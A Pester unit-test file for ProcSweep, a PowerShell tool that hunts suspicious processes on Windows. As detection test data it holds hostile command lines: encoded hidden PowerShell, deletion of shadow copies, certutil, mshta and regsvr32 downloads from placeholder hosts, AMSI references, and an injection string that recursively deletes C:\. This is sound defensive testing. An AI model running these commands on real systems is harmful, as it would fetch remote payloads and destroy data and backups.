#requires -Version 5.1
# Pester 5 unit tests for ProcSweep's pure functions (no system changes).
# Attack-like strings are split with + so AMSI does not flag this test file itself.
#   Install-Module Pester -MinimumVersion 5.0 -Force -SkipPublisherCheck -Scope CurrentUser
#   Invoke-Pester .\tests -Output Detailed

BeforeAll {
    . (Join-Path $PSScriptRoot '..\ProcSweep.ps1') -NoElevate
}

Describe 'Get-EditDistance' {
    It 'computes distances' {
        Get-EditDistance 'svchost' 'svchost' | Should -Be 0
        Get-EditDistance 'svchost' 'svchosts' | Should -Be 1
        Get-EditDistance '' 'abc' | Should -Be 3
    }
}

Describe 'Test-Typosquat' {
    It 'flags look-alike names' {
        Test-Typosquat 'svch0st.exe' | Should -Not -BeNullOrEmpty
        Test-Typosquat 'svchosts.exe' | Should -Not -BeNullOrEmpty
        Test-Typosquat 'lsasss.exe' | Should -Not -BeNullOrEmpty
    }
    It 'ignores real and unrelated names' {
        Test-Typosquat 'svchost.exe' | Should -BeNullOrEmpty
        Test-Typosquat 'notepad.exe' | Should -BeNullOrEmpty
        Test-Typosquat 'a.exe' | Should -BeNullOrEmpty
    }
}

Describe 'Get-LocationScore' {
    It 'scores risky folders' {
        (Get-LocationScore 'C:\Users\x\AppData\Local\Temp\a.exe')[0] | Should -Be 30
        (Get-LocationScore 'C:\$Recycle.Bin\S-1-5-21\a.exe')[0] | Should -Be 40
        (Get-LocationScore 'C:\Users\x\AppData\Roaming\svchost.exe')[0] | Should -Be 25
        (Get-LocationScore 'C:\Users\Public\a.exe')[0] | Should -Be 25
    }
    It 'does not score system or program folders' {
        (Get-LocationScore 'C:\Windows\System32\svchost.exe')[0] | Should -Be 0
        (Get-LocationScore 'C:\Program Files\App\app.exe')[0] | Should -Be 0
    }
    It 'survives empty input' {
        (Get-LocationScore '')[0] | Should -Be 0
    }
}

Describe 'Test-Masquerade' {
    It 'flags system names in the wrong folder' {
        Test-Masquerade 'C:\Users\x\AppData\Roaming\svchost.exe' | Should -Not -BeNullOrEmpty
        Test-Masquerade 'C:\Windows\svchost.exe' | Should -Not -BeNullOrEmpty
    }
    It 'accepts the real locations' {
        Test-Masquerade "$env:windir\System32\svchost.exe" | Should -BeNullOrEmpty
        Test-Masquerade "$env:windir\SysWOW64\svchost.exe" | Should -BeNullOrEmpty
        Test-Masquerade "$env:windir\explorer.exe" | Should -BeNullOrEmpty
    }
}

Describe 'Measure-CommandLine' {
    It 'scores malicious PowerShell' {
        $r = Measure-CommandLine 'powershell.exe' 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA'
        $r.Score | Should -BeGreaterOrEqual 55
    }
    It 'ignores ordinary PowerShell' {
        (Measure-CommandLine 'powershell.exe' 'powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Tools\x.ps1').Score | Should -Be 0
    }
    It 'flags ransomware commands from any program' {
        (Measure-CommandLine 'cmd.exe' ('cmd /c vssadmin delete ' + 'shadows /all /quiet')).Score | Should -BeGreaterOrEqual 70
        (Measure-CommandLine '' ('vssadmin.exe delete ' + 'shadows /all')).Score | Should -BeGreaterOrEqual 70
    }
    It 'flags LOLBin abuse' {
        (Measure-CommandLine 'certutil.exe' ('certutil -url' + 'cache -f http://1.2.3.4/a.exe a.exe')).Score | Should -BeGreaterOrEqual 65
        (Measure-CommandLine 'mshta.exe' ('mshta ' + 'http://evil.example/a.hta')).Score | Should -BeGreaterOrEqual 45
        (Measure-CommandLine 'regsvr32.exe' ('regsvr32 /s /n /u /i:http://x/a.sct ' + 'scr' + 'obj.dll')).Score | Should -BeGreaterOrEqual 55
    }
    It 'still matches keywords that are spelled with character classes in the rules' {
        (Measure-CommandLine 'powershell.exe' ('powershell -c (New-Object Net.Web' + 'Client).Download' + 'String(''http://x'')')).Score | Should -BeGreaterOrEqual 30
        (Measure-CommandLine 'powershell.exe' ('powershell -c [System.Management.Automation.Ams' + 'iUtils]')).Score | Should -BeGreaterOrEqual 45
        (Measure-CommandLine 'powershell.exe' ('powershell -c [Convert]::From' + 'Base64String(''QQ=='')')).Score | Should -BeGreaterOrEqual 20
    }
    It 'survives empty input' {
        (Measure-CommandLine '' '').Score | Should -Be 0
    }
}

Describe 'Get-CommandTarget' {
    It 'splits quoted paths' {
        $t = Get-CommandTarget '"C:\Program Files\Vendor\app.exe" --background'
        $t.Exe | Should -Be 'C:\Program Files\Vendor\app.exe'
        $t.Arguments | Should -Be '--background'
    }
    It 'finds rundll32 payloads' {
        $t = Get-CommandTarget 'rundll32.exe C:\Users\x\AppData\Local\Temp\evil.dll,Start'
        $t.Payload | Should -Be 'C:\Users\x\AppData\Local\Temp\evil.dll'
    }
    It 'finds script payloads' {
        $t = Get-CommandTarget 'wscript.exe "C:\Users\Public\run.vbs"'
        $t.Payload | Should -Be 'C:\Users\Public\run.vbs'
    }
    It 'resolves bare system tools' {
        (Get-CommandTarget 'cmd /c echo hi').Exe | Should -Be "$env:windir\System32\cmd.exe"
    }
    It 'survives malformed input' {
        { Get-CommandTarget '"' } | Should -Not -Throw
        { Get-CommandTarget 'C:\a<b>|c.exe :: "' } | Should -Not -Throw
        { Get-CommandTarget '' } | Should -Not -Throw
    }
}

Describe 'Measure-File' {
    It 'does not throw on hostile paths' {
        { Measure-File -Path 'C:\a<>|"?.exe' -Context Process } | Should -Not -Throw
        { Measure-File -Path ('C:\Users\x\invoice' + [char]0x202E + 'fdp.exe') -Context Process } | Should -Not -Throw
    }
    It 'flags right-to-left override and double extensions' {
        (Measure-File -Path ('C:\Users\x\Downloads\invoice' + [char]0x202E + 'fdp.exe') -Context File).Score | Should -BeGreaterOrEqual 60
        (Measure-File -Path 'C:\Users\x\Downloads\invoice.pdf.exe' -Context File).Score | Should -BeGreaterOrEqual 40
    }
    It 'trusts a real Microsoft binary' {
        (Measure-File -Path "$env:windir\System32\svchost.exe" -Context Process).Score | Should -Be 0
    }
}

Describe 'Get-Techniques' {
    It 'maps reasons to ATT&CK' {
        Get-Techniques 'process | named like the Windows file svchost.exe but runs from the wrong folder (masquerading)' | Should -Contain 'T1036.005'
        Get-Techniques 'Autostart: Scheduled task | Base64-encoded PowerShell command' | Should -Contain 'T1053.005'
        Get-Techniques 'Hijack: IFEO debugger | x' | Should -Contain 'T1546.012'
    }
    It 'returns nothing for neutral text' {
        @(Get-Techniques 'nothing to see') | Should -HaveCount 0
    }
}

Describe 'ConvertTo-PSLiteral' {
    It 'escapes quotes, including typographic ones' {
        ConvertTo-PSLiteral "it's" | Should -Be "'it''s'"
        ConvertTo-PSLiteral ("a" + [char]0x2019 + "b") | Should -Be ("'a" + [char]0x2019 + [char]0x2019 + "b'")
        ConvertTo-PSLiteral $null | Should -Be "''"
    }
    It 'produces a literal that evaluates back to the input' {
        $evil = "x'; Remove-Item C:\ -Recurse; '"
        $lit = ConvertTo-PSLiteral $evil
        ([scriptblock]::Create($lit)).Invoke()[0] | Should -Be $evil
    }
}

Describe 'Test-PublicIp' {
    It 'separates private and public' {
        Test-PublicIp '10.1.2.3' | Should -BeFalse
        Test-PublicIp '192.168.1.1' | Should -BeFalse
        Test-PublicIp '172.20.0.1' | Should -BeFalse
        Test-PublicIp '::1' | Should -BeFalse
        Test-PublicIp '8.8.8.8' | Should -BeTrue
        Test-PublicIp '' | Should -BeFalse
    }
}

Describe 'Intel list' {
    It 'loads LOLDrivers and drops malformed rows' {
        $script:LolDrivers = $null
        $lol = Get-LolDrivers
        $lol.Count | Should -BeGreaterThan 1000
        foreach ($k in @($lol.Keys)[0..20]) { $k | Should -Match '^[0-9A-F]{64}$' }
    }
}

Describe 'HTML report helpers' {
    It 'escapes markup' {
        ConvertTo-HtmlText '<script>alert("x")</script>' | Should -Be '&lt;script&gt;alert(&quot;x&quot;)&lt;/script&gt;'
    }
    It 'only links real technique IDs' {
        Get-TechniqueLinks @('T1059.001') | Should -Match 'attack\.mitre\.org/techniques/T1059/001/'
        Get-TechniqueLinks @('javascript:alert(1)', '"><b>') | Should -Be ''
    }
}

Describe 'Test-SameProcess' {
    It 'recognises the current process' {
        $me = Get-Process -Id $PID
        Test-SameProcess ([pscustomobject]@{ Pid = $PID; Started = $me.StartTime }) | Should -BeTrue
    }
    It 'detects PID reuse and missing processes' {
        Test-SameProcess ([pscustomobject]@{ Pid = $PID; Started = (Get-Date).AddYears(-5) }) | Should -BeFalse
        Test-SameProcess ([pscustomobject]@{ Pid = 999999; Started = $null }) | Should -BeFalse
    }
}

Describe 'Browser and remote-access detection' {
    It 'flags browsers started with remote debugging or unpacked extensions' {
        (Measure-CommandLine 'chrome.exe' ('chrome.exe --headless --remote-debugging' + '-port=9222')).Score | Should -BeGreaterOrEqual 70
        (Measure-CommandLine 'msedge.exe' ('msedge.exe --load-' + 'extension=C:\Users\x\AppData\Local\ext')).Score | Should -BeGreaterOrEqual 60
        (Measure-CommandLine 'chrome.exe' 'chrome.exe --profile-directory=Default').Score | Should -Be 0
    }
    It 'recognises remote-access tools by file name' {
        'anydesk.exe' | Should -Match $script:RatPattern
        'screenconnect.clientservice.exe' | Should -Match $script:RatPattern
        'quickassist.exe' | Should -Match $script:RatPattern
        'notepad.exe' | Should -Not -Match $script:RatPattern
    }
    It 'maps the new reasons to ATT&CK' {
        Get-Techniques 'remote-access tool running' | Should -Contain 'T1219'
        Get-Techniques 'browser remote debugging enabled' | Should -Contain 'T1539'
        Get-Techniques 'executable PE image in private memory' | Should -Contain 'T1055'
    }
}

Describe 'Memory scan' {
    It 'compiles and scans the current process without errors' {
        Initialize-MemApi | Should -BeTrue
        $hits = [ProcSweep.Mem]::FindPrivatePE($PID)
        ($null -eq $hits) | Should -BeFalse -Because 'the current process can always be opened (an empty list means clean)'
        @($hits).Count | Should -BeLessThan 5
    }
    It 'returns null for a process that does not exist' {
        [ProcSweep.Mem]::FindPrivatePE(999999) | Should -BeNullOrEmpty
    }
}
